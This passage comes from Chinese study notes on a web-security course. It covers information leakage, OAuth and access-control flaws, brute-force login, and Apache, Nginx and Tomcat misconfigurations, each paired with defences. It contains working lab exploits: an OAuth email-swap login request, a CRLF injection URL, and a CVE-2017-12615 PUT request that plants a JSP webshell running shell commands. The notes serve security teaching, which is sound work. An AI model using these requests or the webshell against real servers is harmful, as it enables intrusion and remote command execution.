5. 发送后**成功绕过授权机制**；页面**列举出了一些用户的用户名信息**，并且可以点击删除按钮将它们删去。

> [!danger] 本示例的核心结论
> "这个**授权绕过漏洞的根本原因就是信息泄露**" —— 应用开发者在设计 Web 应用时需要**避免隐私信息的泄露**，否则很可能对应用产生安全威胁。这说明：信息泄露常常**不是终点，而是下一个高危漏洞的起点**。

#### 信息泄露漏洞的防御（p316）

**前提**：造成信息泄露的途径多种多样，**很难全面做好防御**，但仍要采取措施**降低可能性**。

**三条措施（必背）**：

| # | 措施 | 说明 |
| --- | --- | --- |
| 1 | **让所有开发者知道什么是敏感信息** | 因为有些信息**看起来很安全、没什么危险之处**，但事实上它的泄露会给应用造成极大安全威胁 |
| 2 | **让报错信息趋于通用化** | 而不是在报错信息中将一些**关于应用运行方式的线索**传递给攻击者 |
| 3 | **彻底理解配置信息与安全执行策略，禁用不需要的功能** | 防止这些功能造成信息泄露问题 |

#### 总结与思考题（p316-p317）

- 定义：攻击者发起预期外操作 → Web 应用无意展示敏感信息；
- 示例：`robots.txt`、备份文件、报错信息（飞狗示例 → 泄露大量技术细节）、非必要敏感信息；
- 原因三类：调试信息漏删 / 页面未正确配置 / 不安全设计；
- 防御三条：认知敏感信息 / 报错通用化 / 禁用不需要的功能。

> [!question] 思考题（原文）
> "你觉得还有什么方法能帮助 Web 应用抵御信息泄露漏洞吗？"
> → 精选留言可作为补充答案：
> - **孜孜**（2022-02-27）：把 **error handle 逻辑处理移交给统一模块**，然后使用 **log 系统记录错误信息**，并且 **log 要有 mask（脱敏）**。
> - **几叶星辰**（2022-02-25）：**哪些属于敏感信息，需要（先）定义吧？** 例如**软件版本、文件路径**等等。

### 27｜用户账户安全：账户安全体系设计方案与实践（p319）

> [!abstract] 本讲主线
> 账户体系带来便利（一个账号打通聊天/付款/打车/游戏），也带来巨大风险（别人登录你的微信会怎样：看聊天记录、诈骗好友、使用零钱、破坏游戏账号）。本讲从**三个方面**展开：**OAuth 开放授权 → 访问控制漏洞及权限提升 → 身份验证漏洞**，每一部分都是"原理 → 示例 → 防御"，最后补充一节"**实践 OAuth 2.0 时，使用不当可能会导致哪些安全漏洞**"（5 类）。

#### OAuth 开放授权（p320-p326）

##### OAuth 的功能（p320-p321）

| 维度 | 内容 |
| --- | --- |
| 定位 | OAuth 是一种常用的**授权框架** |
| 作用 | Web 应用程序可以利用它，对**另一个 Web 应用的用户账户**发起访问请求 |
| 关键特性 | 允许用户**指定给另一个 Web 应用什么权限**，而**无需将自己的登录凭据全部发送**给请求授权的应用程序 |
| 版本说明 | 如今使用的授权机制几乎都是 **OAuth2.0**，所以本讲讲的 OAuth 指 **OAuth2.0** |
| 双面性 | 带来极大便利，但也容易在执行过程中产生错误 → **OAuth 授权漏洞**，可帮助攻击者**获取其他用户的隐私信息，甚至绕过身份验证机制** |

##### OAuth 的实现方式（p321-p322）

**三方参与**：待授权的 Web 应用、**授权用户**、**OAuth 服务提供者**。

**两种被广泛使用的授权类型**：**授权码授权**、**隐形授权**（原文指出这两类在授权过程中都会经历下图六个阶段）。

**六个阶段（原文归纳为 4 步）**：

| 阶段 | 内容 |
| --- | --- |
| 1 | 待授权的 Web 应用**发起获取用户数据的请求**，请求中包含**授权类型**以及它**想要的访问权限** |
| 2 | 授权用户**自动登录到授权页面**，同意待授权 Web 应用发起的获取数据请求 |
| 3 | 待授权的 Web 应用**收到一个唯一的访问令牌**，这个令牌可以证明用户允许它访问请求的数据 |
| 4 | 客户端**使用这个令牌去调用相应的 API 接口**，从保存用户数据的**资源服务器**获取到需要的数据，**进而登录成功** |

> [!info] 建议复习原书图表：第 321 页 - 图「OAuth 授权的六个阶段」
> 核心结论：OAuth 的关键是"**令牌代替凭据**"——用户从不把密码交给第三方应用，只交出一个**可限定权限、可撤销**的访问令牌。

##### OAuth 授权漏洞（p322-p325）

**定义**：因为 **OAuth 授权对用户身份的验证方法存在错误**，导致**攻击者无需获取其他用户的授权就能登录上其他用户账户**的问题。

**实战示例（博客 OAuth 登录）**：

1. 博客页面可用其他网络应用账号通过 OAuth 实现授权登录；
2. 输入正确账号密码登录成功，用 BurpSuite 抓包，分析出授权请求如下（原文原样，节选关键行）：

```http
POST /authenticate HTTP/1.1
Host: accd1fdc1ef72178c0ab064f006d0028.web-security-academy.net
Cookie: session=4XXdLxkBBr2PHqqJiuogfnxTH5o84ixX
Content-Length: 103
Sec-Ch-Ua: "Chromium";v="95", ";Not A Brand";v="99"
Accept: application/json
Content-Type: application/json
...
Referer: https://accd1fdc1ef72178c0ab064f006d0028.web-security-academy.net/oaut
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
{"email":"wiener@hotdog.com","username":"wiener","token":"G3dOwAKEb2Dg2UnFfoH2U
```

3. 从请求中容易分析出：**授权的令牌信息即为 `Token` 的内容**；
4. 现已知一个用户的邮箱为 **`carlos@carlos-montoya.net`**，尝试用如下报文实现对这个邮箱对应账户的登录：

```http
POST /authenticate HTTP/1.1
Host: accd1fdc1ef72178c0ab064f006d0028.web-security-academy.net
...
{"email":"carlos@carlos-montoya.net","username":"wiener","token":"G3dOwAKEb2Dg2
```

5. **仅仅需要将用户的邮箱改为 `carlos@carlos-montoya.net`**，就可以尝试利用 OAuth 授权漏洞实现对其他用户账户的登录；
6. 通过点击 **Request in browser** 打开浏览器 → **已经成功登录上别人的账户**。

**根本原因**：它在对用户授权登录时**使用了错误的账户验证方法**——把客户端传来的 `email` 当成了身份依据，而**没有校验该 email 与 token 的归属关系**。

> [!danger] 一句话记住这个漏洞
> **"令牌有效" ≠ "令牌属于你"**。OAuth 服务端必须校验"令牌绑定的用户"与"请求中声称的用户"是否一致，否则就是**越权登录**。

#### 访问控制漏洞及权限提升（p326-p329）

**先说访问控制是什么**：开发者需要考虑**哪些资源是哪种类型的用户可以访问的**。例如某网站用户分为普通用户与管理员：普通用户只可查看及修改**自己的**资料，管理员可查看及修改**其他人的**资料。

**漏洞定义**：当攻击者可以通过一些恶意行为，使得他可以**绕过访问控制**，去执行一些 **Web 应用不允许他执行的操作**，这就是访问控制漏洞。例如普通用户可以查看和修改他人资料 → 即一种**权限提升**行为。

**现状**：在如今的网络应用中，**访问控制错误非常普遍**，并且往往会造成很严重的漏洞。

**实战示例（购物网站 + robots.txt）**：

| 步骤 | 内容 |
| --- | --- |
| 1 | 购物网站用户分两类（普通用户、管理员）；作为普通用户只能购物，但可尝试绕过访问控制执行管理员操作 |
| 2 | 想起第 26 讲的 `robots.txt`——它用来告诉外界**哪些文件允许访问、哪些不允许**；于是先看该 Web 应用是否含有 `robots.txt` |
| 3 | 发现存在 `robots.txt`，从中得知目录下存在一个 **`adminstrator-panel`** 路径；从名称推断它对应**管理员控制台**功能 |
| 4 | 尝试访问 → **已经绕过了访问控制的限制** |

**漏洞原因**：**没有对 `adminstractor-panel` 这个功能做一些保护**，使得任意用户可以通过路径去对它进行访问，进而可以执行管理员才具有的功能。

> [!warning] 原文拼写不一致（必须标注）
> 同一示例中该路径被写作两种形式：**`adminstrator-panel`**（p328）与 **`adminstractor-panel`**（p329），均缺少 `i`（正确拼写应为 `administrator-panel`）。此处**两处均按原文原样保留**，不做统一修正，复习时请注意它们是**同一个路径**。

> [!tip] 与第 01 讲呼应
> 这就是第 01 讲"失效的访问控制"的**具体实例**：**默认允许**导致未授权暴露。修复原则也一致——**默认拒绝**（见第 01 讲五条设计原则、本讲下方访问控制防御第 1 条）。

#### 身份验证漏洞（p329-p335）

**故事引入（原文比喻，很好记）**：兔妈妈出门找食物，大灰狼戴上兔耳朵谎称自己是兔妈妈想让小兔子开门；小兔子**从声音判断出它不是妈妈**没有开门；过段时间兔妈妈回来，小兔子判断出是妈妈才开门。→ **这就是身份验证问题**：大灰狼虽然**宣称**自己是兔妈妈，但小兔子根据**凭据（声音）**判断出它不是。

**Web 中的身份验证**：登录页面就是用来进行身份验证的，因为通常只有用户本人知道自己的账户及密码。它非常重要——**如果没有它，Web 应用就无法正确判断发送请求的用户身份，攻击者可以肆意伪装成其他用户**。

**实战示例（无账号密码却登录成功）**：

| 步骤 | 操作 | 结果 |
| --- | --- | --- |
| 1 | 这是一个用来身份验证的登录界面，通常需输入账号密码才能登录；但我们没有账号密码 | 目标：依然登录成功 |
| 2 | 随意输入账号密码，点击登录 | 收到响应：**`Invalid username`**——页面**直接告诉我们用户名无效** |
| 3 | 利用一个**常用的用户名字典**对它进行**暴力破解** | 尝试获取有效用户名 |
| 4 | 查看暴力破解结果，**寻找响应长度不同的报文** | 响应与众不同 → 很可能代表该用户名有效。由于响应内容**由"无效的用户名"变为"错误的密码"**，可判断出 **`af` 是一个有效的用户名** |
| 5 | 将用户名改为 `af`，再次用**常见的密码字典**对密码暴力破解 | — |
| 6 | 再次寻找**报文长度不一致**的请求 | 发现 payload 为 **`12345`**，且响应中**没有报密码错误** → 用户名 `af` 的密码是 `12345` |
| 7 | 验证 | **登录成功** |

> [!tip] 爆破判定的通用方法（本例提炼）
> **用户名枚举靠"响应内容差异"**（Invalid username → 错误密码）；**密码爆破靠"响应长度差异 + 无错误信息"**。这与第 03 讲 ERP 案例里"用 Burp 爆破 0000-9999"是同一套方法论。

**结论**：这是一个典型的身份验证漏洞，**用暴力破解的方式获取到账号及密码**，攻击者完全可以据此**伪装成其他用户**进行操作。

#### 防御方案（p335-p336）

##### OAuth 漏洞的防御（p335）

| 措施 | 说明 |
| --- | --- |
| **对授权服务器**：让授权令牌**仅仅可用一次** | 很好地避免授权令牌的**重复使用** |
| **对待授权客户端应用**：将授权令牌**绑定发起授权请求的用户** | 使得攻击者**无法使用自己的授权令牌来登录其他用户的账户** |

##### 访问控制漏洞及权限提升的防御（p336）

| # | 方法 | 说明 |
| --- | --- | --- |
| 1 | **将所有非公开的资源默认设置为拒绝访问** | 避免因为**忘记配置拒绝访问**而导致的访问控制漏洞 |
| 2 | **对 Web 应用做好充分的访问测试**，确保它们按照设计的方式运行 | 防止因为**执行过程出错**导致的访问控制漏洞 |

##### 身份验证漏洞的防御（p336）

| # | 原则 | 说明 |
| --- | --- | --- |
| 1 | **注意验证用户的凭据** | 确保这个凭据**只有用户拥有，且他人无法伪造**，防止他人盗用身份 |
| 2 | **在登录时防止暴力破解** | 可以用**验证码**等操作来**增加攻击者的攻击成本** |
| 3 | **多次检查身份验证逻辑** | 防止因为**验证逻辑出现错误**导致身份验证漏洞 |

#### 拓展：实践 OAuth 2.0 时，使用不当可能会导致哪些安全漏洞？（p338-p345）

> [!info] 本段为原文插入的 OAuth 2.0 实践专题，共 5 类漏洞：**CSRF 攻击、XSS 攻击、水平越权、授权码失窃、重定向 URI 被篡改**。原文以"极客时间 / 微信绑定 / 小兔打单软件"为贯穿案例。

##### ① CSRF 攻击（p338-p340）

**CSRF 定义（原文）**：恶意软件让浏览器向**已完成用户身份认证的网站**发起请求，并执行有害的操作，就是跨站请求伪造攻击。

**攻击过程（原文逐步描述）**：
1. 软件 A 扮演攻击者，其开发者按正常流程使用极客时间；**当该攻击者授权后拿到授权码 `codeA` 之后"立即按下暂停键"，不继续往下走**；第三方软件 B（Web 版极客时间）扮演被攻击对象，**最终受害者是用户**；
2. 极客时间用于接收授权码的**回调地址为 `https://time.geekbang.org/callback`**；用户 G 已在极客时间平台登录且已授权（**有登录态**）；
3. 攻击者软件 A 在自己的网站上**构造了一个恶意页面**；如果用户 G 被诱导点击这个恶意页面，结果就是**极客时间使用 `codeA` 值去继续 OAuth 2.0 的流程** → 走完一个 CSRF 攻击过程；
4. **如果将 OAuth 2.0 用于身份认证**，就会造成严重后果：用户 G 使用的极客时间的**授权上下文环境**跟攻击者软件 A 的授权上下文环境**绑定在了一起**；
5. 具体危害：假如极客时间提供"**账号与微信账号绑定**"功能（用户先用极客时间账号登录，再绑定微信，以便后续用微信登录）。攻击者软件 A 已事先用自己的极客时间账号完成绑定（即**已可用自己的微信账号登录极客时间**）。此时软件 A 发起授权请求并构造攻击页面，诱导用户 G 点击 → **后面换取授权的访问令牌 `access_token`，以及通过 `access_token` 获取的信息就都是攻击者软件 A 的了** → **相当于用户 G 把自己的极客时间账号跟攻击者 A 的微信账号绑定在了一起**。

**防御：使用 `state` 参数（原文方案）**：
- ① 当极客时间请求授权码时**附带一个自己生成的 `state` 参数值**；同时**授权服务将这个随机的 `state` 值跟授权码 `code` 一起返回**给极客时间；
- ② 当极客时间接收到授权码时，要在**自己这一侧做 `state` 参数值的比对校验**：**相同就继续流程，否则直接拒绝后续流程**；
- ③ 这样软件 A 要想再发起 **CSRF** 攻击，就必须另外构造一个 `state` 值，而 `state` 是**随机数值**且生成时遵从"**被猜中的概率要极小**"的建议，因此**没那么容易被伪造**。

**本质总结（原文）**：软件 A（攻击者）**用自己的授权码 `codeA` 的值，通过 CSRF 攻击"替换"了软件 B 的授权码的值**。

> [!info] 建议复习原书图表：第 338 页 - 图「OAuth 2.0 中的 CSRF 攻击流程」
> 核心结论：`state` 参数解决的是"**这个 code 是不是我自己发起的那次授权产生的**"——即**授权流程的绑定**，而不是 code 本身的保密性。

##### ② XSS 攻击（p340-p341）

1. 主要手段是**将恶意脚本注入到请求的输入中**；
2. 当请求抵达**受保护资源服务**时，系统需要做校验（第三方软件身份合法性校验、`access_token` 校验），若都不能通过则返回错误信息；
3. **大多数情况下，受保护资源会把输入的内容（如 `app_id invalid`、`access_token invalid`）再回显一遍**，这时就会被 **XSS** 攻击者捕获到机会——攻击者传入恶意的、搜集用户数据的 JavaScript 代码，**受保护资源服务直接原路返回到用户页面**，用户触发这些代码时就会遭受攻击；
4. 修复方法与其他网站防御 XSS 类似，简单方法就是**对此类非法信息做转义过滤**，例如对包含 **`<script>`、`<img>`、`<a>`** 等标签的信息进行转义过滤。

##### ③ 水平越权（p341-p343）

**定义**：在请求受保护资源服务数据的时候，**服务端应用程序未校验这条数据是否归属于当前授权的请求用户**。这样不法者用自己获得的授权访问受保护资源服务时，**有可能获取其他用户的数据**，导致**水平越权**漏洞。攻击者可越权的操作有**增加、删除、修改和查询**，无论更新还是查询都有相当的危害性。

**示例（小兔打单软件）**：
- 商家 A 和商家 B 都购买并使用了第三方"小兔打单软件"，且都给它做了授权 → 小兔打单软件可以**获取商家 A 和 B 的订单数据**；
- 软件提供**根据订单 ID 查询订单数据**的功能 → **商家 A 可以获取商家 B 的订单数据吗？答案是：极有可能的**；
- 在开放平台环境下，**授权关系的校验一般由"开放网关"这一层处理**（因为受保护资源服务会散落在各个业务支持部门）。请求数据通过开放网关后，由 `access_token` 获取用户身份（如**商家 ID**），**透传**到受保护资源服务（上游接口提供方系统）；
- **如果受保护资源服务没有对"商家 ID"和"订单 ID"做归属判断**，就有可能发生商家 A 获取商家 B 订单数据的问题 → **水平越权**。

**为什么容易遗漏（原文两点）**：
- ① **开放网关**的作用是把 `access_token` 转换成真实用户信息（商家 ID）再传递到接口提供方，**数据归属判断逻辑只能在接口提供方内部处理**；
- ② 数据提供方往往会认为"开放出的接口是被**跟自己一个公司的系统**所调用的"，**容易忽略水平校验的逻辑处理**。

> [!tip] 修复要点
> 在设计之初就**增加归属关系判断**（例如订单 ID 与商家 ID 的归属关系判断），就能在很大程度上避免这个漏洞。

##### ④ 授权码失窃（p343-p344）

**场景**：第三方软件 A 有合法的 `app_id` 和 `app_secret`，请求访问令牌时是合法的。用户 G 对第三方软件 B（极客时间）进行授权并产生了授权码 **`codeB`**，但**并没有对攻击者软件 A 授权** —— 此时软件 A 本不能访问用户 G 的数据。**但如果软件 A 获取了这个 `codeB`**，是不是就能够在没有获得用户 G 授权的情况下访问用户 G 的数据了？

**问题根源（两点）**：
- ① **授权服务在进行授权码校验的时候，没有校验 `app_id_B`**；
- ② 软件 B（极客时间）使用过一次 `codeB` 的值之后，**授权服务没有删除这个 `codeB`**。

**修复**：**通过校验 `app_id_B`，并删除掉使用过一次的授权码及其对应的访问令牌**，就可以从根本上杜绝授权码失窃带来的危害。

##### ⑤ 重定向 URI 被篡改（p344-p345）

**问题**：有的时候，授权服务提供方**并没有对第三方软件的回调 URI 做完整性要求和完整性校验**。例如第三方软件 B（极客时间）的详细回调 URI 是 `https://time.geekbang.org/callback`，那么在**完整性校验缺失**的情况下，**只要以 `https://time.geekbang.org` 开始的回调 URI 地址，都会被认为是合法的**。

**攻击过程**：
1. 黑客在 `https://time.geekbang.org/page/` 下创建一个页面 **`hacker.html`**（内容可以很简单，目的就是**让请求能够抵达攻击者的服务**）；
2. 黑客将构造的攻击页面放到 `https://time.geekbang.org/page/hacker.html` 上，同时构造出一个新的重定向 URI：

```text
https://time.geekbang.org/page/welcome/back.html../hacker.html
```

3. 黑客利用**钓鱼手段**诱导用户去点击这个地址；这样当授权服务响应并重定向时，**授权码 `code` 就返回到了 `hacker.html` 这个页面上**；
4. 黑客在 `https://clientA.com/catch` 页面上**解析 `Referrer` 头部**就会得到用户的授权码，继而就可以像"授权码失窃"场景中那样去**换取访问令牌**。

**修复**：如果授权服务要求的回调 URI 是 `https://time.geekbang.org/callback`，并**做了回调 URI 的完整性校验**，那么被篡改之后的回调地址 `https://time.geekbang.org/page/welcome/back.html../hacker.html` **就不会被授权服务去发起重定向请求**。

#### 总结与思考题（p336-p337，p347）

- 用户账户安全分三部分：**OAuth 开放授权 / 访问控制漏洞及权限提升 / 身份验证漏洞**；
- OAuth：待授权应用请求权限 → 用户登录 OAuth 服务器并授权 → OAuth 服务器返回访问令牌 → 完成授权；**漏洞根因是对用户身份的验证方法存在错误**；
- 访问控制：措施不完善 → 可绕过 → **权限提升**；
- 身份验证：机制不够完善 → 攻击者可绕过它登录别人账号。

> [!question] 思考题（原文）
> "你觉得保证用户账户安全的难点有哪些？"
> → 精选留言：
> - **DoHer4S**（2022-03-02）：**保护用户账户的难点在用户自身，人才是最脆弱的**（社会工程学视角）。
> - **几叶星辰**（2022-02-25）：追问**身份的识别有哪些因素，哪些必选、哪些可选**：IP、账号、密码、预留问题、答案、验证码？
> - **peter**（2022-02-26）四问：① 以"张三用微信号登录网易云音乐"为例，三方分别对应谁？OAuth 服务提供者是腾讯还是独立第三方机构？② 访问令牌每次授权是不同的吗？用过后下次会变吗？③ "客户端就可以使用这个令牌去调用相应的 API 接口"中的"客户端"是指谁（用户吗）？④ "用户凭据"是指什么（是用户账号吗）？
> → 以上留言**原文均未附作者答复**。

## 第六篇 配置、会话与组件供应链（讲 28-32，p349-p433）

> [!abstract] 本篇主线
> 议题从"代码写错"扩展到"**系统是怎么被配置和组装起来的**"：安全配置错误（Apache/Nginx/Tomcat）、Session 与 Cookie、HTTP Header 安全标志、易受攻击和过时的组件（DevSecOps）、软件和数据完整性故障（SolarWinds）。共同点：**代码可能完全正确，但配置和供应链照样能让系统沦陷**。

### 28｜安全配置错误：安全问题不只是代码安全（p349）

> [!abstract] 本讲主线
> 以 **Django 报错页面**引入（DEBUG 未关 → 暴露所有路径），然后逐一展开三类典型中间件配置问题：**Apache（AddHandler 导致任意 PHP 解析）、Nginx（CRLF 注入）、Tomcat（CVE-2017-12615 任意写文件）**，最后给出三条安全实践原则。

#### 引入：Django 的 DEBUG 报错页面（p349-p350）

**现象**：使用 Django 编写后端程序时经常看到的报错页面，**在这个报错页面中可以看到这个 Web 应用的所有路径**，这对 Web 应用来说是**极其危险的**。

**原因**：从页面最下方的提示信息可知，这是由于在 **Django 的配置文件中没有将 `DEBUG` 改为 `False`** 导致的。

> [!tip] 一句话结论
> **这就是一个由于配置错误导致的 Web 应用安全问题**——代码没有错，错的是配置。而"安全问题不只是代码安全"正是本讲标题。

#### Apache 配置安全问题（p350-p355）

**Apache 简介**：世界使用排名**第一**的 Web 服务器软件；兼容性很好，可在 Linux 与 Windows 中运行；开发者用它来运行开发的 Web 服务；可简单理解为——在一台机器上配置好 Apache 服务器，可利用它**响应 HTML 页面的访问请求**。

**配置文件**：通常为 **`httpd.conf`**，启动 Web 应用前首先需要对其进行配置修改。

**关键配置项（原文原样）**：

```apache
AddHandler application/x-httpd-php .php
```

- 作用：希望 Apache 在遇到扩展名为 PHP 的页面文件时，**将它用 `x-httpd-php` 来解析**；
- 配置后**重启 Apache 服务**，配置即可生效。

**Apache 的基本特性（核心考点）**：**Apache 是从前往后开始识别文件扩展名的**。例如遇到文件 **`test.php.xyz.jpg`** 时，它会把 **PHP 识别为文件的扩展名**，从而根据之前的配置，选择用 `x-httpd-php` 来对它进行解析。

**实战示例（文件上传靶场）**：

| 步骤 | 内容 |
| --- | --- |
| 1 | 文件上传靶场**安全等级设为高**，它**可以成功拦截所有 PHP 后缀的文件**（防止上传 PHP 恶意文件） |
| 2 | 将恶意 PHP 文件名设置为 **`test.php.xyz.jpg`** → **绕过文件上传检测**，成功上传到 `images` 文件夹 |
| 3 | 文件内容为：`<?php phpinfo();?>` |
| 4 | 尝试访问 → **Apache 服务器无法解析这一文件** → 该 Web 应用**目前是安全的**，攻击者无法通过上传 `test.php.xyz.jpg` 去执行恶意 PHP 代码 |
| 5 | 在 Apache 配置文件 **`apache2.conf`** 中加入 `AddHandler application/x-httpd-php .php`，**重启 Apache2 服务** |
| 6 | 再次访问上传文件 → **上传的恶意 PHP 代码已经被执行**，这个 Web 应用不再安全 |

**文件内容（原文原样）**：

```php
<?php phpinfo();?>
```

> [!danger] 漏洞成因拆解（必背）
> - 原本的 Web 应用是**安全的**：它成功拦截了以 `.php` 结尾的文件上传，并且**不允许用 `x-httpd-php` 来解析结尾不是 `.php` 的文件**——"这是无懈可击的"；
> - 但开发者在配置文件中**错误地加上 `AddHandler application/x-httpd-php .php`**，使得 Web 应用**可以用 `x-httpd-php` 来解析 PHP 类型的文件，就算它的结尾不是 `.php`** → 给了攻击者可乘之机。

> [!warning] 与 **文件上传绕过** 的关系
> 本例是"**上传绕过 + 解析配置**"的组合链：绕过靠的是**多层扩展名混淆**（`test.php.xyz.jpg`），生效靠的是 **Apache 从前往后识别扩展名 + AddHandler 配置**。任缺其一，攻击都不成立。

#### Nginx 配置安全问题（p355-p358）

**Nginx 简介**：一个**高性能的 HTTP 和反向代理 Web 服务器**，可在 Unix 以及 Linux 中运行；应用非常广泛，**百度、京东、新浪、网易以及腾讯**都有使用。

**CRLF 是什么**：CRLF 其实就是两个字符，**CR 与 LF**，它们分别代表**回车**以及**换行**。事实上，**在 HTTP 报文中，行与行之间使用的就是 CRLF 间隔**。

**有问题的 Nginx 配置（原文原样）**：

```nginx
server {
      listen 8080;
      root /usr/share/nginx/html;
      index index.html;
      server_name _;
      location / {
      return 302 https://$host$uri;
  }
}
```

**问题所在（最后一行）**：

```nginx
return 302 https://$host$uri;
```

- 这行代码可以使原本对主机的 **HTTP 请求跳转到 HTTPS 请求**；
- **`$host`**：可简单理解为原始请求中的 host 信息；
- **`$uri`**：**安全问题产生的关键**，它代表请求中**解码后的请求路径**。

**攻击载荷（原文原样）**：

```text
http://ip:port/%0a%0dSet-Cookie:%20a=test
```

**原理**：这个 URL 中，**`%0a` 经过解码之后就是 CR，`%0d` 经过解码之后则为 LF，`%20` 解码之后对应为空格**。所以 Nginx 在对 `$uri` 进行解码时，会将 `%0a%0d` 解码为 **CRLF**，这会使得 **HTTP 报文换行**，然后发起 **`Set-Cookie` 的请求**，这就是 **CRLF 注入**的效果。

**实证**：
- 先访问 `127.0.0.1:8080` → Nginx 成功让页面跳转到 HTTPS 服务，且**页面中没有 cookie 信息**；
- 再访问 `127.0.0.1:8080/%0a%0dSet-Cookie:%20a=test` → 页面同样跳转为 HTTPS 服务，**但此时多出了响应 Cookie 信息** → **CRLF 注入成功，并且成功执行了 `Set-Cookie` 指令**。

> [!warning] 原文技术性错误（必须标注，不要照抄）
> 原文写："`%0a` 经过解码之后就是 **CR**，`%0d` 经过解码之后则为 **LF**"。**这是反的**：按 ASCII/URL 编码标准，`%0a` = LF（`\n`，换行），`%0d` = CR（`\r`，回车）——即 **CRLF 的顺序是 `%0d%0a`**。原文此处将二者写反，**本笔记按原文保留并在此明确更正**。
> 另外原文也提到"靶场页面显示无法访问此网站"，原因是**靶场仅用来演示 Nginx 配置问题、并没有实际页面支撑**，对测试不造成影响。

**修复方案**：不要在 `return 302` 中直接拼接**用户可控且已解码**的 `$uri`；应使用 `$request_uri`（未解码）或对跳转目标做严格白名单/编码，并确保对用户可控内容做 CRLF 过滤。

#### Tomcat 配置安全问题（p358-p361）

**Tomcat 简介**：一个**免费的开放源代码的 Web 应用服务器**，属于**轻量级应用服务器**，在中小型系统和并发访问用户不是很多的场合下被普遍使用；实际上 Tomcat 是 **Apache 服务器的扩展**，但运行时**独立运行**（作为一个与 Apache 独立的进程单独运行）。

**知名安全配置问题：CVE-2017-12615**

**触发条件（三个同时满足）**：
1. Tomcat 运行在 **Windows** 主机上；
2. 在 **`conf/web.xml`** 配置文件中将 **`DefaultServlet readonly` 设置为 `false`**；
3. **启用了 HTTP PUT 请求方法**；
→ 导致**任意写文件**的安全问题。

**实战步骤**：

**步骤 1：打开靶场** —— 登录谜团（**mituan.zone**）并选择【**Tomcat 专题：CVE-2017-12615**】靶机。

**步骤 2：BurpSuite 拦截，获取原始报文（原文原样）**：

```http
GET / HTTP/1.1
Host: 45e308724beb41f1943f19e8652afb2e.app.mituan.zone:8080
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
```

**步骤 3：改造为 PUT 报文并写入 `1.jsp`（原文原样）**：

```http
PUT /1.jsp/ / HTTP/1.1
Host: 45e308724beb41f1943f19e8652afb2e.app.mituan.zone:8080
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
<%
       java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter
     int a = -1;
     byte[] b = new byte[2048];
     out.print("<pre>");
     while((a=in.read(b)) != -1){
                   out.println(new String(b));
           }
     out.print("</pre>");
%>
```

**绕过原理（原文说明）**：修改后的报文可以向 Tomcat 服务器尝试写入 **`1.jsp`** 文件，`1.jsp` 的内容为报文下方 `<% %>` 内的部分；**这部分的功能就是获取 GET 方式上传的参数 `i`，并将它当作命令去执行**。

**步骤 4：验证** —— 访问路径 **`/1.jsp?i= ls -l`**，其中 `1.jsp` 是刚写入的文件，`?i=ls -l` 是通过 GET 方式上传参数 `i` 并将值设为 `ls -l`。

**步骤 5：结果** —— 页面响应为**一些文件信息**，代表 `ls -l` 命令运行成功，也代表这个 Tomcat 服务器**存在安全配置问题**。

> [!note] 两个技术细节（原文未明说，复习补充）
> - `PUT /1.jsp/ /` 中 **`1.jsp` 后加 `/`** 是关键：Tomcat 在 Windows 下会把 `1.jsp/` 中的斜杠处理掉，从而绕过对 `.jsp` 后缀的写入限制（这是 CVE-2017-12615 的核心手法）；
> - 写入的 JSP 本质是 **WebShell**，`Runtime.getRuntime().exec(request.getParameter("i"))` 即第 18 讲讲到的**危险命令执行 API**（Java `Runtime.exec`）在真实场景中的体现。

#### 安全实践：避免安全配置错误的三条原则（p361）

| # | 原则 | 说明 |
| --- | --- | --- |
| 1 | **最小服务原则** | 将 Web 应用**不需要的服务进行关闭或限制**，防止攻击者通过这些服务发起恶意行为 |
| 2 | **通用化的报错设置** | 将报错信息设置得**通用化**，使报错信息中**不包含错误发生的细节信息**，防止因此导致的敏感信息泄露 |
| 3 | **修改默认账户信息** | 将 Web 应用**默认的账户信息进行修改**，尽量让账户密码变得复杂；否则攻击者很容易猜出账户信息，**登录进 Web 应用的管理后台** |

> [!tip] 与第 26 讲的呼应
> 原则 2"通用化报错"与第 26 讲信息泄露防御第 2 条**完全一致**；原则 1"最小服务"与第 04 讲"最小权限原则"是同一思想在**服务维度**的延伸。

#### 总结与思考题（p361-p362）

- Apache：`AddHandler` 配置不当 + 复杂扩展名上传绕过 → 任意 PHP 代码执行；
- Nginx：配置不当 → **CRLF 注入** → 可设置 HTTP 请求指令（如 `Set-Cookie`）；
- Tomcat：`readonly=false` + PUT → **任意写入文件** → 任意命令执行（CVE-2017-12615）；
- 抵御：**最小服务原则 / 通用化报错设置 / 修改默认账户**。

> [!question] 思考题（原文）
> "除了这节课中提到的安全配置错误，你还能想到其他 Web 应用相关的安全配置错误吗？" —— 原文未附留言答复。
> 精选留言：
> - **几叶星辰**（2022-03-01）：建议把**漏洞原因**说一下（如 `add_handler` 配置导致不安全），**payload 提供一下**，并问"这里面有无**安全基线**的例子呢？"
> - **peter**（2022-03-01）四问：① nginx 为什么加了 CRLF 以后就会发起 `Set-Cookie` 请求？不加 CRLF 会是什么结果？② `PUT /1.jsp` 为什么会把后面 `<% %>` 的内容写入文件？③ tomcat 为什么将 `DefaultServlet readonly` 设置为 false 后就会出现 PUT 请求的问题？④ apache 服务器不支持 java，对吗？
> → **原文均未附作者答复**。

### 29｜Session 与 Cookie：账户体系的安全设计原理（p364）

> [!abstract] 本讲主线
> 由一个生活现象引入——"不小心关掉页面再打开，**竟然还是登录状态**"。答案是**保持登录的认证**，其实现机制是**会话管理**。本讲：身份认证方式 → 登录过程认证 vs 保持登录认证 → 会话管理（为什么需要） → 基于 session 的认证（含**会话固定攻击**） → 基于 Token 的认证（含 **JWT 结构与密钥爆破**） → 单点登录。

#### 身份认证的方式与两大类型（p364-p366）

**5 种认证方式**：最典型的**账号密码**；此外还有 **cookie（session）**、**Token**、**数字证书**、**手机验证码**。

**两种类型（必背分法）**：

